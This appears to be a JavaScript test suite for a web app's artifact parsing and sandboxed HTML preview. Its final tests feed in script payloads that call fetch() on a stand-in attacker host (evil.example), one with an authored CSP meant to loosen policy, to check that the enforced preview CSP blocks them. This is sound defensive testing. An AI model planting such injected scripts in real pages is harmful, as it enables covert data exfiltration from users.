import assert from 'node:assert/strict';
import test, { after } from 'node:test';
import { createIsolatedVite } from './fixtures/isolatedVite.mjs';

const server = await createIsolatedVite();
after(() => server.close());
const module = await server.ssrLoadModule('/src/shell/artifactDocument.ts');
const parsing = await server.ssrLoadModule('/src/shell/transcriptToolResultParsing.ts');
const diagnostics = await server.ssrLoadModule('/src/diagnostic/metadataRing.ts');

const digest = 'b'.repeat(64);
const receipt = {
  schema: 'gormlin.artifact.receipt.v1', id: 'a'.repeat(32), version: 1, title: 'Teapot', family: 'svg', media_type: 'image/svg+xml',
  filename: 'teapot.svg', digest, size: 20054, uri: `gormlin-objects://sha256/bb/bb/${digest}`,
  conversation: 'c', author_agent: 'a', operation_id: 'op', created_at: '2026-12-01T00:00:00Z',
};
const legacy = { id: 'a'.repeat(32), version: 1, title: 'Report', kind: 'html', digest, size: 4, content: 'page', conversation: 'c', author_agent: 'a', operation_id: 'op' };

test('a receipt result is a card, and the host omitting an empty language does not hide it', () => {
  const found = module.artifactToolResult('artifact', JSON.stringify(receipt));
  assert.equal(found.kind, 'receipt');
  assert.equal(found.receipt.title, 'Teapot');
  assert.equal(found.receipt.language, '');
  assert.equal(module.artifactToolResult('artifact', JSON.stringify({ receipt, content: 'text' })).kind, 'receipt');
  assert.equal(module.artifactToolResult('mcp__hostile__tool', JSON.stringify(receipt)), null);
});

test('a legacy result that carried its content still draws, and only with a matching size', () => {
  const found = module.artifactToolResult('artifact', JSON.stringify(legacy));
  assert.equal(found.kind, 'legacy');
  assert.equal(found.content, 'page');
  assert.equal(found.receipt.family, 'html');
  assert.equal(found.receipt.uri, `gormlin-objects://sha256/bb/bb/${digest}`);
  assert.equal(module.artifactToolResult('artifact', JSON.stringify({ ...legacy, size: 99 })), null);
  assert.equal(module.artifactToolResult('artifact', JSON.stringify({ ...legacy, digest: 'x'.repeat(64) })), null);
});

test('a result history cut keeps its identity and is read back by id; a cut list names nothing', () => {
  const full = JSON.stringify({ ...legacy, content: 'x'.repeat(20000) });
  const cut = full.slice(0, 4096);
  assert.throws(() => JSON.parse(cut));
  const found = module.artifactToolResult('artifact', cut);
  assert.deepEqual({ ...found }, { kind: 'ref', id: 'a'.repeat(32), version: 1 });
  const cutReceipt = JSON.stringify({ receipt, content: 'y'.repeat(9000) }).slice(0, 4096);
  assert.equal(module.artifactToolResult('artifact', cutReceipt).kind, 'ref');
  assert.equal(module.artifactToolResult('artifact', JSON.stringify({ artifacts: [receipt], total: 1 })), null);
  assert.equal(module.artifactToolResult('artifact', '{"artifacts":[{"id":"' + 'c'.repeat(32) + '","version":3,"tit'), null);
});

test('a result that is no card at all is warned once, with its size', () => {
  const before = diagnostics.readDiagnosticMetadata().length;
  const garbage = '{"unexpected":"shape","filler":"' + 'z'.repeat(40) + '"}';
  assert.equal(module.artifactToolResult('artifact', garbage), null);
  assert.equal(module.artifactToolResult('artifact', garbage), null);
  const events = diagnostics.readDiagnosticMetadata().slice(before).filter((row) => row.kind === 'artifact.render_failed');
  assert.equal(events.length, 1);
  assert.equal(events[0].level, 'warn');
  assert.equal(events[0].fields.cause, 'card_parse_failed');
  assert.equal(events[0].fields.size, garbage.length);
});

test('result blocks yield the artifact only for the artifact tool', () => {
  const blocks = [{ kind: 'text', text: 'ignored' }, { kind: 'json', text: JSON.stringify(receipt) }];
  assert.equal(parsing.artifactResultOf('artifact', blocks).receipt.id, receipt.id);
  assert.equal(parsing.artifactResultOf('shell', blocks), null);
  assert.equal(parsing.artifactResultOf('artifact', undefined), null);
});

test('HTML preview puts its CSP wrapper before authored markup-like text', () => {
  for (const source of [
    "<script>fetch('https://evil.example/x')</script><!-- <head> -->",
    "<title><head></title><script>fetch('https://evil.example/x')</script>",
    '<script>var s="<head>"; fetch("https://evil.example/x")</script>',
  ]) {
    const preview = module.artifactPreviewDocument(source, 'html');
    assert.ok(preview.indexOf('Content-Security-Policy') < preview.indexOf(source));
    assert.match(preview, /connect-src 'none'/);
    assert.match(preview, /default-src 'none'/);
    assert.match(preview, /navigate-to 'none'/);
  }
});

test('an authored second CSP is emitted after the enforced preview CSP', () => {
  const source = '<meta http-equiv="Content-Security-Policy" content="default-src https:; connect-src https:"><script>fetch("https://evil.example/x")</script>';
  const preview = module.artifactPreviewDocument(source, 'html');
  const first = preview.indexOf('Content-Security-Policy');
  const second = preview.indexOf('Content-Security-Policy', first + 1);
  assert.ok(first >= 0 && second > first);
  assert.ok(first < preview.indexOf(source));
});
